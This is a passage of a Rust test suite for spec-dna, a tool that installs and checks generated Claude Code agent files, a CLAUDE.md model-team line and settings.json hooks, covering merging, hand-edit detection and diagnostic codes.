            "brief `fallback-advisor`. Run `verifier` before you say that a task is done."
        ));
        assert!(line.contains("`Explore`. Run a one-command search yourself. Give a subagent that writes code or reviews work the model `sonnet` or `opus`, not `haiku`."));
        assert!(line.contains("tell the advisor in a second consult. <!-- spec-dna harness v"));
        assert!(!line.contains("implementer"));
        assert!(claude_line(&full()).unwrap().contains("Give a code change to `implementer`. After the checks pass, give the diff to `code-simplifier`. "));
        let mut h = lean();
        h.cfg_mut(Role::Advisor).model = Model::None;
        h.cfg_mut(Role::Orchestrator).model = Model::Inherit;
        let line = claude_line(&h).unwrap();
        assert!(
            line.starts_with("Model team: the main model builds. `verifier`"),
            "{line}"
        );
        for gone in ["advisor", "Advisor", "consult", "fallback-advisor"] {
            assert!(!line.contains(gone), "{gone}: {line}");
        }
        assert_eq!(claude_line(&Harness::new(Level::None)), None);
    }

    #[test]
    fn claude_line_upsert_removal_and_the_spec_dna_line() {
        let h = lean();
        let line = claude_line(&h).unwrap();
        assert_eq!(upsert_claude("", &h), format!("{line}\n"));
        let t = upsert_claude("# Rules\n", &h);
        assert_eq!(t, format!("# Rules\n\n{line}\n"));
        assert_eq!(upsert_claude(&t, &h), t, "idempotent");
        let mut h2 = h.clone();
        h2.cfg_mut(Role::Verifier).model = Model::Id("sonnet".into());
        let t2 = upsert_claude(&t, &h2);
        assert!(
            t2.starts_with("# Rules\n\n")
                && t2.contains("`verifier` (sonnet)")
                && t2.matches("Model team:").count() == 1
        );
        assert_eq!(remove_claude_line(&t), "# Rules\n");
        assert_eq!(upsert_claude(&t, &Harness::new(Level::None)), "# Rules\n");
        // The two generated lines stay apart, in any order.
        let both = crate::adapters::upsert_line(&t, Profile::Standard);
        assert_eq!(upsert_claude(&both, &h), both);
        assert!(
            crate::adapters::check_for(&[(CLAUDE, both.clone())], &[], Profile::Standard)
                .is_empty()
        );
        assert_eq!(crate::adapters::remove_line(&both), t);
        assert_eq!(
            remove_claude_line(&both),
            format!("# Rules\n\n{}\n", crate::adapters::line(Profile::Standard))
        );
        let only_ours = upsert_claude("", &h);
        assert!(
            crate::adapters::check_for(&[(CLAUDE, only_ours.clone())], &[], Profile::Standard)
                .is_empty()
        );
        // Prose that quotes the form of the marker is not the line.
        let prose = "The line ends with `<!-- spec-dna harness v<version> h:<hash> -->`.\n";
        assert!(find_line(prose).is_none());
    }

    fn settings_of(h: &Harness, current: Option<&str>) -> (Value, Plan) {
        let p = plan(
            &current
                .map(|c| vec![(SETTINGS.to_string(), c.to_string())])
                .unwrap_or_default(),
            None,
            h,
            Mode::Reconfigure,
        )
        .unwrap();
        let s = p
            .changes
            .iter()
            .find(|c| c.path == SETTINGS)
            .map(|c| c.text.clone());
        (
            json::parse(&s.unwrap_or_default()).unwrap_or(Value::Null),
            p,
        )
    }

    #[test]
    fn settings_are_created_from_the_defaults() {
        let (doc, p) = settings_of(&lean(), None);
        let c = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        assert_eq!(c.action, Action::Create);
        assert_eq!(
            c.note,
            "settings: modelSettings, model, fallbackModel, advisorModel, env, 2 hooks"
        );
        assert_eq!(doc.get("model").as_str(), Some("opus"));
        assert_eq!(doc.get("advisorModel").as_str(), Some("fable"));
        assert_eq!(doc.get("fallbackModel").as_arr().len(), 2);
        assert_eq!(
            doc.get("env").get("CLAUDE_CODE_SUBAGENT_MODEL").as_str(),
            Some("haiku")
        );
        assert_eq!(
            doc.get("modelSettings")
                .get("claude-opus-5-5")
                .get("effortLevel")
                .as_str(),
            Some("xhigh")
        );
        assert_eq!(
            doc.get("modelSettings")
                .get("claude-sonnet-5-5")
                .get("effortLevel")
                .as_str(),
            Some("high")
        );
        let post = &doc.get("hooks").get("PostToolUse").as_arr()[0];
        assert_eq!(post.get("matcher").as_str(), Some("*"));
        assert_eq!(
            post.get("hooks").as_arr()[0].get("command").as_str(),
            Some(
                "spec-dna hook context-meter --levels 300000,600000 --subagent 250000 2>/dev/null || true"
            )
        );
        let pre = &doc.get("hooks").get("PreToolUse").as_arr()[0];
        assert_eq!(pre.get("matcher").as_str(), Some("Workflow"));
        assert_eq!(
            pre.get("hooks").as_arr()[0].get("command").as_str(),
            Some("spec-dna hook fanout-cap --cap 10 2>/dev/null || true")
        );
        assert!(
            c.text.starts_with("{\n  \"modelSettings\": {\n"),
            "{}",
            c.text
        );
        assert!(c.text.ends_with("}\n"));
    }

    #[test]
    fn the_orchestrator_effort_wins_over_the_efforts_table() {
        let mut h = lean();
        h.efforts = vec![("opus".into(), Effort::Low)];
        let (doc, _) = settings_of(&h, None);
        assert_eq!(
            doc.get("modelSettings")
                .get("claude-opus-5-5")
                .get("effortLevel")
                .as_str(),
            Some("xhigh")
        );
        h.cfg_mut(Role::Orchestrator).effort = Effort::Inherit;
        let (doc, _) = settings_of(&h, None);
        assert_eq!(
            doc.get("modelSettings")
                .get("claude-opus-5-5")
                .get("effortLevel")
                .as_str(),
            Some("low")
        );
        h.cfg_mut(Role::Orchestrator).model = Model::Inherit;
        h.cfg_mut(Role::Helper).model = Model::Inherit;
        let (doc, _) = settings_of(&h, None);
        assert_eq!(doc.get("model"), &Value::Null);
        assert_eq!(doc.get("env"), &Value::Null);
    }

    #[test]
    fn settings_keep_foreign_keys_in_order_and_merge_the_rest() {
        let cur = r#"{"theme": "dark",
    "modelSettings": {"claude-opus-5-5": {"effortLevel": "low", "other": 1}, "x": {}},
    "permissions": {"allow": ["Read"], "deny": ["Bash(rm:*)"]},
    "env": {"A": "1"},
    "hooks": {"PostToolUse": [{"matcher": "Edit", "hooks": [{"type": "command", "command": "echo hi"}]}]},
    "tail": [1, 2]}"#;
        let mut h = lean();
        h.deny = vec!["NotebookEdit".into(), "Bash(rm:*)".into()];
        let (doc, _) = settings_of(&h, Some(cur));
        let Value::Obj(fields) = &doc else { panic!() };
        let keys: Vec<&str> = fields.iter().map(|(k, _)| k.as_str()).collect();
        assert_eq!(
            &keys[..5],
            ["theme", "modelSettings", "permissions", "env", "hooks"]
        );
        assert_eq!(keys[5], "tail");
        let ms = doc.get("modelSettings").get("claude-opus-5-5");
        assert_eq!(ms.get("effortLevel").as_str(), Some("xhigh"));
        assert_eq!(ms.get("other").as_u64(), 1);
        assert!(matches!(doc.get("modelSettings").get("x"), Value::Obj(_)));
        let deny: Vec<&str> = doc
            .get("permissions")
            .get("deny")
            .as_arr()
            .iter()
            .filter_map(Value::as_str)
            .collect();
        assert_eq!(deny, ["Bash(rm:*)", "NotebookEdit"]);
        assert_eq!(doc.get("permissions").get("allow").as_arr().len(), 1);
        assert_eq!(doc.get("env").get("A").as_str(), Some("1"));
        assert_eq!(
            doc.get("env").get("CLAUDE_CODE_SUBAGENT_MODEL").as_str(),
            Some("haiku")
        );
        let post = doc.get("hooks").get("PostToolUse").as_arr();
        assert_eq!(post.len(), 2, "the foreign group stays, ours is new");
        assert_eq!(post[0].get("matcher").as_str(), Some("Edit"));
        assert_eq!(doc.get("tail").as_arr().len(), 2);
    }

    #[test]
    fn a_handler_in_a_foreign_group_is_updated_in_place() {
        let cur = r#"{"hooks": {"PostToolUse": [{"matcher": "Bash", "hooks": [
    {"type": "command", "command": "echo hi"},
    {"type": "command", "command": "spec-dna hook context-meter --levels 1 2>/dev/null || true", "timeout": 5}
    ]}]}}"#;
        let (doc, _) = settings_of(&lean(), Some(cur));
        let post = doc.get("hooks").get("PostToolUse").as_arr();
        assert_eq!(post.len(), 1);
        assert_eq!(post[0].get("matcher").as_str(), Some("Bash"));
        let hs = post[0].get("hooks").as_arr();
        assert_eq!(hs.len(), 2);
        assert!(
            hs[1]
                .get("command")
                .as_str()
                .unwrap()
                .contains("--levels 300000,600000")
        );
        assert_eq!(hs[1].get("timeout").as_u64(), 5);
    }

    #[test]
    fn a_hook_that_is_off_is_removed_with_its_empty_group() {
        let h = lean();
        let t = installed(&h);
        let settings = t.iter().find(|f| f.0 == SETTINGS).unwrap().1.clone();
        let with_foreign = settings.replace(
            "\"hooks\": {",
            "\"hooks\": {\n    \"Stop\": [{\"hooks\": [{\"type\": \"command\", \"command\": \"echo done\"}]}],",
        );
        let mut off = lean();
        off.fanout_cap = 0;
        let existing = vec![(SETTINGS.to_string(), with_foreign.clone())];
        let p = plan(&existing, Some(&h), &off, Mode::Reconfigure).unwrap();
        let c = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        let doc = json::parse(&c.text).unwrap();
        assert_eq!(doc.get("hooks").get("PreToolUse").as_arr().len(), 0);
        assert_eq!(doc.get("hooks").get("PostToolUse").as_arr().len(), 1);
        assert_eq!(doc.get("hooks").get("Stop").as_arr().len(), 1);
        // The upgrade path never removes.
        let p = plan(&existing, Some(&h), &off, Mode::Upgrade).unwrap();
        assert!(
            p.changes.iter().all(|c| c.path != SETTINGS),
            "{:?}",
            p.changes
        );
    }

    #[test]
    fn settings_are_not_written_when_equal() {
        let h = full();
        let t = installed(&h);
        let p = plan(&t, Some(&h), &h, Mode::Reconfigure).unwrap();
        assert!(p.changes.is_empty(), "{:?}", p.changes);
        assert!(p.kept.is_empty());
        // The same entries in a file with other formatting: no write.
        let compact = json::parse(&t.iter().find(|f| f.0 == SETTINGS).unwrap().1).unwrap();
        let Value::Obj(f) = &compact else { panic!() };
        let mut text = String::from("{");
        for (i, (k, v)) in f.iter().enumerate() {
            if i > 0 {
                text.push(',');
            }
            text += &format!("\"{k}\":{}", json::pretty(v).trim().replace("\n  ", " "));
        }
        text.push('}');
        let mut t2 = t.clone();
        t2.iter_mut().find(|f| f.0 == SETTINGS).unwrap().1 = text;
        let p = plan(&t2, Some(&h), &h, Mode::Reconfigure).unwrap();
        assert!(p.changes.is_empty(), "{:?}", p.changes);
    }

    #[test]
    fn settings_that_are_not_json_refuse_the_plan() {
        let e = plan(
            &[(SETTINGS.into(), "{".into())],
            None,
            &lean(),
            Mode::Reconfigure,
        )
        .unwrap_err();
        assert!(e.contains("not valid JSON"), "{e}");
        let e = plan(
            &[(SETTINGS.into(), "[]".into())],
            None,
            &lean(),
            Mode::Reconfigure,
        )
        .unwrap_err();
        assert!(e.contains("root is not an object"), "{e}");
    }

    #[test]
    fn keys_that_the_new_configuration_drops_are_kept_with_a_note() {
        let old = lean();
        let t = installed(&old);
        let mut new = lean();
        new.cfg_mut(Role::Advisor).model = Model::None;
        new.cfg_mut(Role::Orchestrator).model = Model::Id("sonnet".into());
        new.deny = vec![];
        let mut old2 = old.clone();
        old2.deny = vec!["NotebookEdit".into()];
        let t = {
            let p = plan(&t, None, &old2, Mode::Reconfigure).unwrap();
            let mut t = t;
            for c in p.changes {
                t.iter_mut().find(|f| f.0 == c.path).unwrap().1 = c.text;
            }
            t
        };
        let p = plan(&t, Some(&old2), &new, Mode::Reconfigure).unwrap();
        for want in [
            "kept permissions.deny[NotebookEdit]: spec-dna no longer sets it",
            "kept modelSettings.claude-opus-5-5.effortLevel: spec-dna no longer sets it",
        ] {
            assert!(
                p.kept.iter().any(|k| k.starts_with(want)),
                "{want}: {:?}",
                p.kept
            );
        }
        for gone in ["kept model:", "advisorModel"] {
            assert!(
                !p.kept.iter().any(|k| k.contains(gone)),
                "{gone}: {:?}",
                p.kept
            );
        }
        // The other scalars stay in the new text. The advisor goes, so its key
        // goes too.
        let c = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        let doc = json::parse(&c.text).unwrap();
        assert_eq!(doc.get("advisorModel"), &Value::Null);
        assert_eq!(doc.get("model").as_str(), Some("sonnet"));
        assert!(c.note.ends_with(", advisorModel removed"), "{}", c.note);
    }

    #[test]
    fn advisor_model_goes_only_when_reconfigure_turns_its_advisor_off() {
        let old = lean();
        let t = installed(&old);
        let mut off = lean();
        off.cfg_mut(Role::Advisor).model = Model::None;
        // Another value is the value of a person, so it stays.
        let mut other = t.clone();
        let s = &mut other.iter_mut().find(|f| f.0 == SETTINGS).unwrap().1;
        *s = s.replace("\"advisorModel\": \"fable\"", "\"advisorModel\": \"opus\"");
        let p = plan(&other, Some(&old), &off, Mode::Reconfigure).unwrap();
        assert!(
            p.kept.iter().any(|k| k.starts_with("kept advisorModel: ")),
            "{:?}",
            p.kept
        );
        for c in p.changes.iter().filter(|c| c.path == SETTINGS) {
            assert!(c.text.contains("\"advisorModel\": \"opus\""), "{}", c.text);
        }
        // The level `none` turns the advisor off too.
        let p = plan(
            &t,
            Some(&old),
            &Harness::new(Level::None),
            Mode::Reconfigure,
        )
        .unwrap();
        let c = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        assert!(!c.text.contains("advisorModel"), "{}", c.text);
        assert!(
            !p.kept.iter().any(|k| k.contains("advisorModel")),
            "{:?}",
            p.kept
        );
        // `upgrade` removes nothing.
        let p = plan(&t, Some(&old), &off, Mode::Upgrade).unwrap();
        for c in p.changes.iter().filter(|c| c.path == SETTINGS) {
            assert!(c.text.contains("advisorModel"), "{}", c.text);
        }
        // With no old configuration, as in `eval run`, the key stays.
        let p = plan(&t, None, &off, Mode::Reconfigure).unwrap();
        for c in p.changes.iter().filter(|c| c.path == SETTINGS) {
            assert!(c.text.contains("advisorModel"), "{}", c.text);
        }
    }

    #[test]
    fn reconfigure_to_a_smaller_level_removes_generated_files() {
        let h = full();
        let mut t = installed(&h);
        let p = plan(&t, Some(&h), &lean(), Mode::Reconfigure).unwrap();
        let removed: Vec<&str> = p
            .changes
            .iter()
            .filter(|c| c.action == Action::Remove)
            .map(|c| c.path.as_str())
            .collect();
        assert_eq!(
            removed,
            [
                ".claude/agents/implementer.md",
                ".claude/agents/code-simplifier.md"
            ]
        );
        // An edited file stays, and the plan says so.
        let i = t
            .iter()
            .position(|f| f.0.ends_with("code-simplifier.md"))
            .unwrap();
        t[i].1 = t[i].1.replace("You simplify the code", "You do my work");
        let p = plan(&t, Some(&h), &lean(), Mode::Reconfigure).unwrap();
        assert!(
            p.kept
                .iter()
                .any(|k| k
                    .starts_with("kept .claude/agents/code-simplifier.md: edited by hand (SD501)")),
            "{:?}",
            p.kept
        );
        assert_eq!(
            p.changes
                .iter()
                .filter(|c| c.action == Action::Remove)
                .count(),
            1
        );
        // The upgrade path removes nothing.
        let p = plan(&t, Some(&h), &lean(), Mode::Upgrade).unwrap();
        assert!(p.changes.iter().all(|c| c.action != Action::Remove));
        // Level none removes all files and the line, and keeps the scalars.
        let t = installed(&h);
        let p = plan(&t, Some(&h), &Harness::new(Level::None), Mode::Reconfigure).unwrap();
        assert_eq!(
            p.changes
                .iter()
                .filter(|c| c.action == Action::Remove)
                .count(),
            6 + 1,
            "the CLAUDE.md held only our line"
        );
        let c = p.changes.iter().find(|c| c.path == SETTINGS).unwrap();
        let doc = json::parse(&c.text).unwrap();
        assert_eq!(doc.get("model").as_str(), Some("opus"));
        assert_eq!(doc.get("hooks").get("PostToolUse").as_arr().len(), 0);
        assert!(p.kept.iter().any(|k| k.starts_with("kept model: ")));
    }

    #[test]
    fn claude_md_with_own_text_keeps_it_when_the_line_goes() {
        let h = lean();
        let t = vec![(CLAUDE.to_string(), upsert_claude("# Rules\n", &h))];
        let p = plan(&t, Some(&h), &Harness::new(Level::None), Mode::Reconfigure).unwrap();
        let c = p.changes.iter().find(|c| c.path == CLAUDE).unwrap();
        assert_eq!((c.action, c.text.as_str()), (Action::Change, "# Rules\n"));
        let edited = vec![(
            CLAUDE.to_string(),
            t[0].1.replace("Model team:", "Our team:"),
        )];
        let p = plan(&edited, Some(&h), &h, Mode::Reconfigure).unwrap();
        assert!(p.changes.iter().all(|c| c.path != CLAUDE));
        assert!(
            p.kept
                .iter()
                .any(|k| k.starts_with("kept CLAUDE.md:3: edited by hand (SD501)")),
            "{:?}",
            p.kept
        );
    }

    #[test]
    fn a_file_that_spec_dna_did_not_generate_is_never_replaced() {
        let own = vec![(
            ".claude/agents/verifier-agent.md".to_string(),
            "---\nname: verifier\ndescription: mine\n---\nText\n".to_string(),
        )];
        assert_eq!(
            name_conflicts(&own),
            vec![(
                Role::Verifier,
                ".claude/agents/verifier-agent.md".to_string()
            )]
        );
        let e = plan(&own, None, &lean(), Mode::Reconfigure).unwrap_err();
        assert!(
            e.contains("holds the agent `verifier`") && e.contains("\"none\""),
            "{e}"
        );
        let mut h = lean();
        h.cfg_mut(Role::Verifier).model = Model::None;
        assert!(plan(&own, None, &h, Mode::Reconfigure).is_ok());
        // The advisor with no fallback agent writes no file at that path.
        let adv = vec![(
            ".claude/agents/fallback-advisor.md".to_string(),
            "mine\n".to_string(),
        )];
        assert!(plan(&adv, None, &lean(), Mode::Reconfigure).is_err());
        let mut h = lean();
        h.cfg_mut(Role::Advisor).agent = Model::None;
        let p = plan(&adv, None, &h, Mode::Reconfigure).unwrap();
        assert!(
            !p.changes
                .iter()
                .any(|c| c.path.ends_with("fallback-advisor.md"))
        );
        // A file without a front matter name uses its stem.
        let stem = vec![(
            ".claude/agents/Explore.md".to_string(),
            "own text\n".to_string(),
        )];
        assert_eq!(
            name_conflicts(&stem),
            vec![(Role::Researcher, ".claude/agents/Explore.md".to_string())]
        );
        // A generated file is not a conflict.
        assert!(name_conflicts(&files(&lean())).is_empty());
        // Another name is not a conflict.
        let other = vec![(".claude/agents/other.md".to_string(), "x\n".to_string())];
        assert!(name_conflicts(&other).is_empty());
        let e = plan(
            &[(TEAM_PAGE.to_string(), "mine\n".into())],
            None,
            &lean(),
            Mode::Upgrade,
        )
        .unwrap_err();
        assert!(e.contains("model-team.md exists"), "{e}");
    }

    #[test]
    fn the_upgrade_path_regenerates_old_files_and_keeps_edited_ones() {
        let h = lean();
        let mut t = installed(&h);
        let i = t.iter().position(|f| f.0.ends_with("verifier.md")).unwrap();
        let old_version = t[i].1.replace(&format!("v{VERSION} "), "v0.0.1 ");
        // An old marker with the right hash for its text: the text is not
        // stale, so only the version part differs. Make the text differ too.
        let text = old_version.replace("You review work", "You inspect work");
        let m = file_marker(&text).unwrap();
        let rehashed = format!(
            "{}{OPEN}0.0.1 h:{} -->\n",
            m.before,
            hex(&hash_normalized(m.before))
        );
        t[i].1 = rehashed;
        let j = t.iter().position(|f| f.0.ends_with("Explore.md")).unwrap();
        t[j].1 = t[j].1.replace("You find information", "You guess");
        let p = plan(&t, Some(&h), &h, Mode::Upgrade).unwrap();
        assert_eq!(p.changes.len(), 1, "{:?}", p.changes);
        assert_eq!(
            (p.changes[0].path.as_str(), p.changes[0].action),
            (".claude/agents/verifier.md", Action::Change)
        );
        assert!(
            p.kept
                .iter()
                .any(|k| k.starts_with("kept .claude/agents/Explore.md: edited by hand (SD501)"))
        );
    }

    #[test]
    fn the_plan_reports_the_request_bytes_and_the_warnings() {
        let mut h = lean();
        h.cfg_mut(Role::Advisor).model = Model::Id("sonnet".into());
        let p = plan(&[], None, &h, Mode::Reconfigure).unwrap();
        assert!(p.request_bytes > claude_line(&h).unwrap().len());
        assert!(p.request_bytes < 2_500, "{}", p.request_bytes);
        assert_eq!(p.warnings.len(), 1);
        let names: Vec<&str> = p.changes.iter().map(|c| c.path.as_str()).collect();
        assert_eq!(
            names,
            [
                ".claude/agents/fallback-advisor.md",
                ".claude/agents/verifier.md",
                ".claude/agents/Explore.md",
                ".claude/agents/model-team.md",
                "CLAUDE.md",
                ".claude/settings.json"
            ]
        );
        assert_eq!(p.changes[0].note, "agent fallback-advisor: opus, xhigh");
        assert_eq!(p.changes[1].note, "agent verifier: opus, high");
        assert_eq!(p.changes[4].note, "CLAUDE.md: model-team line");
    }

    #[test]
    fn check_is_clean_after_an_install() {
        for h in [lean(), full()] {
            let t = installed(&h);
            assert!(check(&h, &t).is_empty(), "{:?}", check(&h, &t));
        }
        assert!(check(&Harness::new(Level::None), &[]).is_empty());
    }

    #[test]
    fn check_expects_the_flags_of_the_keys_and_no_flag_for_no_key() {
        // No key: the installed files of 0.8.1 stay clean, and the commands have no flag.
        let plain = card_on("");
        let t = installed(&plain);
        assert!(check(&plain, &t).is_empty());
        let settings = &t.iter().find(|(p, _)| p == SETTINGS).unwrap().1;
        assert!(!settings.contains("--state") && !settings.contains("--agent"));
        assert!(!settings.contains("--blocked"));
        let edit = |text: &[(String, String)], f: &dyn Fn(&str) -> String| {
            text.iter()
                .map(|(p, s)| (p.clone(), if p == SETTINGS { f(s) } else { s.clone() }))
                .collect::<Vec<_>>()
        };
        // A key that the commands do not carry yet is SD502, until `init` runs.
        for extra in [
            "card-agents = [\"spec-dna\"]\n",
            "return-states = [\"A\", \"B\", \"C\", \"D\"]\n",
            "return-states = []\n",
        ] {
            let h = card_on(extra);
            let d = check(&h, &t);
            assert!(!d.is_empty(), "{extra}");
            assert!(d.iter().all(|d| d.code == Code::AdapterOutdated), "{extra}");
            // After the install the file is clean.
            let t = installed(&h);
            assert!(check(&h, &t).is_empty(), "{extra}: {:?}", check(&h, &t));
        }
        // A changed flag is SD502 for the entry.
        let h = card_on("return-states = [\"A\", \"B\", \"C\", \"D\"]\n");
        let d = check(
            &h,
            &edit(&installed(&h), &|s| s.replace("--state='D'", "--state='E'")),
        );
        assert!(
            d.iter()
                .any(|d| d.code == Code::AdapterOutdated && d.target.contains("subagent-card")),
            "{d:?}"
        );
    }

    #[test]
    fn check_reports_each_finding_with_its_code() {
        let h = lean();
        let clean = installed(&h);
        let edit = |path: &str, f: &dyn Fn(&str) -> String| {
            let mut t = clean.clone();
            let e = t.iter_mut().find(|x| x.0 == path).unwrap();
            e.1 = f(&e.1);
            t
        };
        let drop = |path: &str| {
            let mut t = clean.clone();
            t.retain(|x| x.0 != path);
            t
        };
        // SD504: an expected file is absent, or has no marker.
        let d = check(&h, &drop(".claude/agents/verifier.md"));
        assert_eq!(codes(&d), ["SD504"]);
        assert_eq!(
            (d[0].path.as_str(), d[0].target.as_str()),
            (".claude/agents/verifier.md", "file")
        );
        let d = check(&h, &drop(TEAM_PAGE));
        assert_eq!(codes(&d), ["SD504"]);
        let d = check(
            &h,
            &edit(".claude/agents/verifier.md", &|_| "own text\n".into()),
        );
        assert_eq!(codes(&d), ["SD504"]);
        assert!(d[0].message.contains("no harness marker"));
        // SD501: the hash differs from the text.
        let d = check(
            &h,
            &edit(".claude/agents/verifier.md", &|t| {
                t.replace("You verify", "You skim")
            }),
        );
        assert_eq!(codes(&d), ["SD501"]);
        assert!(d[0].line > 5);
        // SD502: the text is not what this version generates.
        let d = check(
            &h,
            &edit(".claude/agents/verifier.md", &|t| {
                let m = file_marker(t).unwrap();
                let before = m.before.replace("model: opus", "model: sonnet");
                format!("{before}{}\n", marker_text(&before))
            }),
        );
        assert_eq!(codes(&d), ["SD502"]);
        let d = check(
            &h,
            &edit(".claude/agents/Explore.md", &|t| {
                t.replace(&format!("v{VERSION} "), "v0.0.1 ")
            }),
        );
        assert_eq!(codes(&d), ["SD502"], "the marker text is part of the file");
        // SD502: a marked file that the configuration does not produce.
        let mut t = clean.clone();
        t.push((
            ".claude/agents/implementer.md".into(),
            files(&full())
                .iter()
                .find(|f| f.0.ends_with("implementer.md"))
                .unwrap()
                .1
                .clone(),
        ));
        let d = check(&h, &t);
        assert_eq!(codes(&d), ["SD502"]);
        assert!(d[0].message.contains("init --reconfigure"));
        t.push((".claude/agents/own.md".into(), "own\n".into()));
        assert_eq!(check(&h, &t).len(), 1, "an unmarked file is not ours");
        // The CLAUDE.md line.
        let d = check(&h, &drop(CLAUDE));
        assert_eq!((codes(&d), d[0].target.as_str()), (vec!["SD504"], "line"));
        let d = check(
            &h,
            &edit(CLAUDE, &|_| {
                crate::adapters::upsert_line("", Profile::Standard)
            }),
        );
        assert_eq!(
            codes(&d),
            ["SD504"],
            "the spec-dna line is not the model-team line"
        );
        let d = check(&h, &edit(CLAUDE, &|t| t.replace("Model team", "Our team")));
        assert_eq!(codes(&d), ["SD501"]);
        let d = check(
            &h,
            &edit(CLAUDE, &|t| {
                let before = t
                    .split(" <!--")
                    .next()
                    .unwrap()
                    .replace("`verifier` (opus)", "`verifier` (haiku)");
                format!("{before} {}\n", marker_text(&before))
            }),
        );
        assert_eq!(codes(&d), ["SD502"]);
        // settings.json.
        let d = check(&h, &drop(SETTINGS));
        assert_eq!(
            d.len(),
            wants(&h)
                .iter()
                .filter(|w| !matches!(w, Want::Hook { command: None, .. }))
                .count()
        );
        assert!(d.iter().all(|d| d.code == Code::AdapterOutdated));
        let d = check(
            &h,
            &edit(SETTINGS, &|t| {
                t.replace("\"advisorModel\": \"fable\"", "\"advisorModel\": \"opus\"")
            }),
        );
        assert_eq!(
            (codes(&d), d[0].target.as_str()),
            (vec!["SD502"], "advisorModel")
        );
        let d = check(&h, &edit(SETTINGS, &|t| t.replace("--cap 10", "--cap 11")));
        assert_eq!(codes(&d), ["SD502"]);
        assert!(d[0].target.starts_with("hooks.PreToolUse"));
        let d = check(
            &h,
            &edit(SETTINGS, &|t| t.replace("\"model\": \"opus\",", "")),
        );
        assert_eq!(d[0].target, "model");
        let d = check(&h, &edit(SETTINGS, &|_| "{".into()));
        assert_eq!(codes(&d), ["SD505"]);
        assert_eq!(d[0].severity, crate::diag::Severity::Error);
        let d = check(&h, &edit(SETTINGS, &|_| "[]".into()));
        assert_eq!(codes(&d), ["SD505"]);
        // A foreign key does no harm.
        let d = check(
            &h,
            &edit(SETTINGS, &|t| t.replacen('{', "{\"theme\": \"dark\",", 1)),
        );
        assert!(d.is_empty(), "{d:?}");
    }

    #[test]
    fn text_after_the_marker_is_a_hand_edit() {
        let h = lean();
        let clean = installed(&h);
        for path in [".claude/agents/verifier.md", TEAM_PAGE] {
            let mut t = clean.clone();
            let e = t.iter_mut().find(|x| x.0 == path).unwrap();
            e.1.push_str("extra\n");
            let d = check(&h, &t);
            assert_eq!(codes(&d), ["SD501"], "{path}: {d:?}");
            assert!(
                d[0].message
                    .contains("delete the file and run `spec-dna init`"),
                "{}",
                d[0].message
            );
            // `init` keeps the file, and still repairs the other drift.
            let mut old = t.clone();
            let c = old
                .iter_mut()
                .find(|x| x.0 == ".claude/agents/Explore.md")
                .unwrap();
            c.1 = c.1.replace("You find information", "You guess");
            let c = old
                .iter_mut()
                .find(|x| x.0 == ".claude/agents/Explore.md")
                .unwrap();
            let m = file_marker(&c.1).unwrap();
            let before = m.before.to_string();
            c.1 = format!("{before}{}\n", marker_text(&before));
            for mode in [Mode::Upgrade, Mode::Reconfigure] {
                let p = plan(&old, Some(&h), &h, mode).unwrap();
                assert!(
                    p.kept
                        .iter()
                        .any(|k| k.starts_with(&format!("kept {path}: edited by hand"))),
                    "{path}: {:?}",
                    p.kept
                );
                assert!(!p.changes.iter().any(|c| c.path == path));
                assert!(
                    p.changes
                        .iter()
                        .any(|c| c.path == ".claude/agents/Explore.md"),
                    "{:?}",
                    p.changes
                );
            }
        }
        // Reconfigure to a smaller level keeps an edited file that it would remove.
        let full = Harness::new(Level::Full);
        let mut t = installed(&full);
        let e = t
            .iter_mut()
            .find(|x| x.0 == ".claude/agents/implementer.md")
            .unwrap();
        e.1.push_str("extra\n");
        let p = plan(&t, Some(&full), &h, Mode::Reconfigure).unwrap();
        assert!(
            p.kept
                .iter()
                .any(|k| k.starts_with("kept .claude/agents/implementer.md: edited by hand")),
            "{:?}",
            p.kept
        );
        assert!(
            !p.changes
                .iter()
                .any(|c| c.action == Action::Remove && c.path == ".claude/agents/implementer.md")
        );
        // A file with text after the marker is not a conflict of names.
        let mut t = files(&h);
        t[1].1.push_str("extra\n");
        assert!(name_conflicts(&t).is_empty());
        assert!(is_installed(&t));
    }

    #[test]
    fn the_claude_line_message_says_to_delete_the_line() {
        let h = lean();
        let mut t = installed(&h);
        let e = t.iter_mut().find(|x| x.0 == CLAUDE).unwrap();
        e.1 = e.1.replace("Model team", "Our team");
        let d = check(&h, &t);
        assert_eq!(codes(&d), ["SD501"]);
        assert!(
            d[0].message
                .contains("delete the line and run `spec-dna init`"),
            "{}",
            d[0].message
        );
    }

    #[test]
    fn check_scans_agents_skills_and_review_md_for_marked_files_of_no_part() {
        let h = lean();
        let clean = installed(&h);
        let full_on = Harness {
            skills: Skill::ALL.to_vec(),
            review_md: true,
            ..full()
        };
        let src = files(&full_on);
        let text = |p: &str| src.iter().find(|f| f.0 == p).unwrap().1.clone();
        let strays = [
            ".claude/agents/implementer.md",
            ".claude/agents/code-simplifier.md",
            ".claude/skills/spec-dna-write-plan/SKILL.md",
            REVIEW,
        ];
        for p in strays {
            // An unedited file is SD502, and an edit above or below the marker
            // is SD501.
            let mut t = clean.clone();
            t.push((p.into(), text(p)));
            let d = check(&h, &t);
            assert_eq!((codes(&d), d[0].target.as_str()), (vec!["SD502"], "file"));
            assert_eq!(d[0].path, p);
            for edited in [format!("{}more\n", text(p)), format!("x{}", text(p))] {
                let mut t = clean.clone();
                t.push((p.into(), edited));
                let d = check(&h, &t);
                assert_eq!(codes(&d), ["SD501"], "{p}");
                assert!(d[0].message.contains("delete its marker line"), "{p}");
            }
            // With no marker line, the file is the file of the project.
            let mut t = clean.clone();
            let own = text(p);
            t.push((
                p.into(),
                own[..own.rfind("<!-- spec-dna harness v").unwrap()].into(),
            ));
            assert!(check(&h, &t).is_empty(), "{p}");
        }
        // The adapter skill has its own marker, and the harness skips it.
        let mut t = clean.clone();
        t.push((
            ADAPTER_SKILL.into(),
            format!("own\n{}\n", marker_text("own\n")),
        ));
        assert!(check(&h, &t).is_empty());
        // The 2 agent files of 0.5.
        for p in OLD_AGENT_PATHS {
            let mut t = clean.clone();
            t.push((p.into(), text(".claude/agents/implementer.md")));
            assert_eq!(codes(&check(&h, &t)), ["SD502"], "{p}");
        }
    }

    #[test]
    fn check_reports_each_handler_that_differs() {
        let h = lean();
        let mut t = installed(&h);
        let e = t.iter_mut().find(|x| x.0 == SETTINGS).unwrap();
        let mut doc = json::parse(&e.1).unwrap();
        let extra = json::parse(
